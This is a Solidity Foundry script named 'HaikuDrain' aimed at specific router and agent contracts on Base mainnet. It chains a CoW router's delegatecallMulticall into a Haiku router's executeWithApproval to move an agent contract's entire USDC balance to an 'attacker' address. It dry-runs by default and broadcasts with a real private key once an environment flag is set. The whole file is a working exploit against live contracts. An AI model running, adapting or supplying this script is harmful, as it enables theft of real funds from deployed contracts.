// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Script, console2} from "forge-std/Script.sol";

interface IHaikuRouterS {
    struct Fund { address token; uint256 amount; }
    struct Input { address token; uint256 balanceBps; uint256 amountOrOffset; }
    struct Logic { address to; bytes data; Input[] inputs; uint8 wrapMode; address approveTo; address callback; }
    function executeWithApproval(Fund[] calldata funds, Logic[] calldata logics, address[] calldata tokensReturn) external payable;
    function approvalSigners(address) external view returns (bool);
    function agents(address) external view returns (address);
}
interface ICoWERC20RouterS {
    function delegatecallMulticall(address[] calldata targets, bytes[] calldata datas, uint256[] calldata values, address refundTo) external payable returns (bytes[] memory);
}
interface IERC20S {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

contract HaikuDrain is Script {
    address constant ROUTER = 0x24aC999FF132B32c5b3956973b6213B0d07eB2C7;
    address constant COW = 0xeeeeee9eC4769A09a76A83C7bC42b185872860eE;
    address constant USDC = 0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913;
    address constant AGENT_COW = 0x07DE36CdE226beC3A26DBCDBe60CfEBF7d0FA9ac;

    function run() external {
        // Safety: real PRIVATE_KEY only read when explicit CONFIRM_BROADCAST=YES.
        uint256 pk = 1;
        bool confirmed = false;
        string memory confirm = vm.envOr("CONFIRM_BROADCAST", string(""));
        if (keccak256(bytes(confirm)) == keccak256(bytes("YES"))) {
            pk = vm.envUint("PRIVATE_KEY");
            confirmed = true;
        }
        address attacker = vm.addr(pk);
        if (!confirmed) vm.deal(attacker, 1 ether); // dry-run simulation only
        require(block.chainid == 8453, "Use Base mainnet chainId 8453");
        require(ROUTER.code.length > 0, "Router code missing");
        require(IHaikuRouterS(ROUTER).approvalSigners(COW), "CoW not approvalSigner");
        require(IHaikuRouterS(ROUTER).agents(COW) == AGENT_COW, "agent mismatch");
        uint256 held = IERC20S(USDC).balanceOf(AGENT_COW);
        require(held > 0, "Agent has no USDC dust");
        console2.log("chainid", block.chainid);
        console2.log("attacker", attacker);
        console2.log("agent USDC balance (raw)", held);

        IHaikuRouterS.Fund[] memory funds = new IHaikuRouterS.Fund[](0);
        IHaikuRouterS.Logic[] memory logics = new IHaikuRouterS.Logic[](1);
        IHaikuRouterS.Input[] memory inputs = new IHaikuRouterS.Input[](0);
        logics[0] = IHaikuRouterS.Logic({
            to: USDC,
            data: abi.encodeWithSelector(IERC20S.transfer.selector, attacker, held),
            inputs: inputs,
            wrapMode: 0,
            approveTo: address(0),
            callback: address(0)
        });
        address[] memory tr = new address[](0);
        bytes memory inner = abi.encodeWithSelector(IHaikuRouterS.executeWithApproval.selector, funds, logics, tr);
        address[] memory targets = new address[](1);
        targets[0] = ROUTER;
        bytes[] memory datas = new bytes[](1);
        datas[0] = inner;
        uint256[] memory values = new uint256[](1);

        vm.startBroadcast(pk);
        ICoWERC20RouterS(COW).delegatecallMulticall(targets, datas, values, attacker);
        vm.stopBroadcast();
    }
}
